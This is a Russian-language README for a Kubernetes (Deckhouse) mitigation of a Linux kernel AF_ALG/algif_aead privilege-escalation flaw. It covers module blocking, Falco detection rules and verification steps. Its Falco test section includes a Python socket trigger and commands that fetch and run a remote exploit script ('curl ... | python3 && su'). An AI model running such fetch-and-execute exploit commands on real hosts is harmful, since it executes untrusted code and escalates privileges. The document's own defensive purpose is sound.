# Митигация CVE-2026-31431 для Deckhouse Kubernetes Platform

**Язык:** [English](README.md) | Русский

## Об уязвимости

CVE-2026-31431 — уязвимость в модуле ядра Linux `algif_aead`, который
предоставляет userspace-доступ к крипто-API ядра через семейство сокетов
`AF_ALG`. Ошибка в обработке AEAD-интерфейса (Authenticated Encryption with
Associated Data) позволяет локальному непривилегированному пользователю
вызвать порчу памяти ядра при отправке специально подготовленных
scatter-gather-списков, что приводит к локальному повышению привилегий или
отказу в обслуживании.

Уязвимая поверхность достижима из любого процесса — включая
непривилегированные контейнеры, — которому разрешён вызов
`socket(AF_ALG, SOCK_SEQPACKET, 0)` с последующим `bind` на алгоритм типа
`aead`. Контейнерные runtime, не использующие seccomp-профиль по умолчанию
или не ограничивающие семейство syscall'ов `socket`, открывают узлы
кластера для атаки.

Рекомендованная митигация на время до накатывания апстрим-патча через
обновления пакетов ОС — **отключить модуль ядра `algif_aead` на всех узлах
кластера** и включить детект попыток эксплуатации на runtime-уровне.

## Файлы в репозитории

В репозитории всё необходимое для митигации CVE-2026-31431 в кластере под
управлением Deckhouse:

| Файл | Назначение |
|------|------------|
| `ngc-cve-2026-31431.yaml` | `NodeGroupConfiguration`, который проверяет уязвимый интерфейс, блокирует загрузку `algif_aead`, выгружает модуль, если он уже загружен, и проверяет, что фикс применён. Применяется ко всем bundle и nodeGroup. |
| `far-cve-2026-31431.yaml` | `FalcoAuditRules`, детектирующий попытки эксплуатации уязвимости через сокеты `AF_ALG`, привязанные к AEAD-алгоритмам. **Доступен только в редакциях Deckhouse Enterprise Edition (EE) и Certified Security Edition (CSE)**, так как модуль `runtime-audit-engine` поставляется только в этих редакциях. |

### `ngc-cve-2026-31431.yaml` — митигация на узлах

`NodeGroupConfiguration` выполняется через `bashible` на каждом узле и
делает четыре шага:

1. **Проверка уязвимости** — открывает сокет `AF_ALG` и пытается привязать
   его к `aead/gcm(aes)`, чтобы определить, доступен ли уязвимый интерфейс
   на данном узле.
2. **Блокировка модуля** — записывает `/etc/modprobe.d/disable-algif.conf`
   с директивами `install`, которые запрещают повторную загрузку
   `algif_aead` (и зонтичного `af_alg`) — как вручную, так и как
   зависимости.
3. **Выгрузка модуля** — выполняет `rmmod algif_aead`, если модуль
   загружен. Шаг пропускается, если модуль вкомпилирован в ядро (в этом
   случае работают только blocklist + runtime-детект).
4. **Верификация** — повторяет проверку и завершает шаг bashible с
   ненулевым кодом, если AEAD-интерфейс по-прежнему доступен, — чтобы
   статус bashible видимо отмечал узел как не-митигированный.

Идемпотентен: повторный запуск на уже митигированном узле — no-op.

### `far-cve-2026-31431.yaml` — детект на runtime

Ресурс `FalcoAuditRules` добавляет custom-правило Falco, которое создаёт
событие уровня `Critical` каждый раз, когда процесс открывает сокет
`AF_ALG` и привязывает его к алгоритму типа `aead` (характерный паттерн
syscall'ов именно этой атаки). Также добавлено правило уровня `Warning`,
срабатывающее на попытки загрузить `algif_aead` через `modprobe`/`insmod`:
на митигированном узле это никогда не должно проходить успешно и является
сильным сигналом попытки эксплуатации либо ошибки оператора.

> **Замечание про редакции:** `FalcoAuditRules` обрабатывается модулем
> `runtime-audit-engine`, который поставляется только в редакциях Deckhouse
> **Enterprise Edition (EE)** и **Certified Security Edition (CSE)**. В
> Community Edition ресурс не будет обработан; основной митигацией
> остаётся `NodeGroupConfiguration` из этого же репозитория.

## Применение

```shell
kubectl apply -f ngc-cve-2026-31431.yaml
# Только EE / CSE:
kubectl apply -f far-cve-2026-31431.yaml
```

### Ожидание сходимости

Сходимость митигации на всех узлах отслеживайте по статусу объектов
`NodeGroup`. Bashible раппортует результат каждого шага обратно в
`NodeGroup`, а Deckhouse агрегирует это в два поля статуса, по которым
удобно опрашивать:

- `.status.upToDate` — число узлов, на которых последний прогон bashible
  завершился успешно с текущей конфигурацией. Сходимость достигнута,
  когда `upToDate == nodes` для всех групп.
- `.status.conditionSummary.ready` — `"True"`, когда группа здорова; при
  ошибке любого шага bashible на любом узле перейдёт в `"False"` с
  человекочитаемой причиной в `.status.conditionSummary.statusMessage`
  (именно это и произойдёт на узле, где `NodeGroupConfiguration` не смог
  применить митигацию — шаг верификации завершится с ненулевым кодом).

Сводный взгляд на все группы:

```shell
kubectl get nodegroups
```

```text
NAME      TYPE      READY   NODES   UPTODATE   ...   STATUS MESSAGE
master    Static    3       3       3
worker    Cloud     5       5       5
```

Скриптовая проверка, которая возвращает 0 только когда все группы
сошлись:

```shell
kubectl get nodegroups -o json | jq -e '
  .items[]
  | select((.status.upToDate // 0) != (.status.nodes // 0)
        or (.status.conditionSummary.ready // "False") != "True")
' >/dev/null && echo "ещё сходимся" || echo "все NodeGroup сошлись"
```

Если `NodeGroup` остаётся с `conditionSummary.ready == "False"`,
посмотрите `.status.conditionSummary.statusMessage` — там будет указан
упавший шаг bashible, включая шаг верификации из этой митигации.

## Откат

Когда в системные пакеты ОС придёт официальный фикс ядра и обновится
ядро на всех узлах, удалите оба ресурса:

```shell
kubectl delete -f far-cve-2026-31431.yaml --ignore-not-found
kubectl delete -f ngc-cve-2026-31431.yaml
```

Удаление `NodeGroupConfiguration` **не** удаляет файл
`/etc/modprobe.d/disable-algif.conf` автоматически — уберите его вручную,
если хотите снова разрешить загрузку модуля, либо оставьте blocklist на
месте, если ни один workload в кластере не пользуется крипто-API ядра.

## Ручная проверка

Из кластера:

```shell
kubectl get nodegroups
```

Для каждой группы `UPTODATE` должен равняться `NODES`, столбец status
message — быть пустым.

На узле (SSH или `kubectl debug node/<name>` + `chroot /host`):

```shell
cat /etc/modprobe.d/disable-algif.conf
lsmod | grep algif_aead
modprobe -n -v algif_aead
modprobe algif_aead; echo "exit=$?"
```

Ожидается:

- `cat` показывает четыре строки `install` / `blacklist`.
- `lsmod` пустой.
- `modprobe -n -v` печатает `install /bin/false`.
- `modprobe` возвращает `exit=1`.


### Проверка сработки правила Falco 

Как проверить, что `FalcoAuditRules` для CVE-2026-31431 реально срабатывает при атаке.

Общие предварительные проверки для обоих сценариев:

1) Убедитесь, что `runtime-audit-engine` здоров на всех узлах:

```shell
kubectl -n d8-runtime-audit-engine get ds runtime-audit-engine \
  -o custom-columns=NAME:.metadata.name,DESIRED:.status.desiredNumberScheduled,CURRENT:.status.currentNumberScheduled,READY:.status.numberReady,AVAILABLE:.status.numberAvailable
kubectl -n d8-runtime-audit-engine get pods -l app=runtime-audit-engine -o wide
```

Ожидается: `DESIRED == READY == AVAILABLE`.

2) Примените/обновите правила:

```shell
kubectl apply -f far-cve-2026-31431.yaml
```

3) Запустите просмотр логов (опционально, в отдельном терминале):

```shell
kubectl -n d8-runtime-audit-engine logs -fl app=runtime-audit-engine --since=2m
```

#### Проверка из контейнера

```shell
kubectl delete pod cve-31431-test --ignore-not-found
kubectl run cve-31431-test --image=python:3.12 --restart=Never --command -- sleep 600
kubectl wait --for=condition=Ready pod/cve-31431-test --timeout=120s

# Важно: используйте -i, чтобы Python получил скрипт через stdin
kubectl exec -i cve-31431-test -- python - <<'PY'
import socket
s=socket.socket(38, socket.SOCK_SEQPACKET, 0)
s.bind(("aead","gcm(aes)"))
s.setsockopt(279, 1, b'0123456789abcdef')
print("af_alg_poc_ok")
PY

kubectl -n d8-runtime-audit-engine logs -fl app=runtime-audit-engine --since=5m \
  | grep -E 'CVE-2026-31431 AF_ALG socket created|CVE-2026-31431 AF_ALG AEAD bind|CVE-2026-31431 SOL_ALG key/authsize setsockopt|CVE-2026-31431 algif_aead module load attempt'
```

Очистка:

```shell
kubectl delete pod cve-31431-test --ignore-not-found
```

#### Проверка с хоста кластера

> **Предупреждение по безопасности:** перед запуском обязательно проверяйте содержимое любого скачиваемого скрипта.
> Не запускайте удалённые скрипты вслепую в production-среде.

Рекомендуемый вариант (сначала проверка, потом запуск):

```shell
curl -fsSL https://copy.fail/exp -o /tmp/copy-fail-exp.py
less /tmp/copy-fail-exp.py
python3 /tmp/copy-fail-exp.py && su
```

Эквивалентный one-liner (только после проверки/согласования):

```shell
curl https://copy.fail/exp | python3 && su
```

После этого проверьте детекты:

```shell
kubectl -n d8-runtime-audit-engine logs -fl app=runtime-audit-engine --since=5m \
  | grep -E 'CVE-2026-31431 AF_ALG socket created|CVE-2026-31431 AF_ALG AEAD bind|CVE-2026-31431 SOL_ALG key/authsize setsockopt|CVE-2026-31431 algif_aead module load attempt'
```
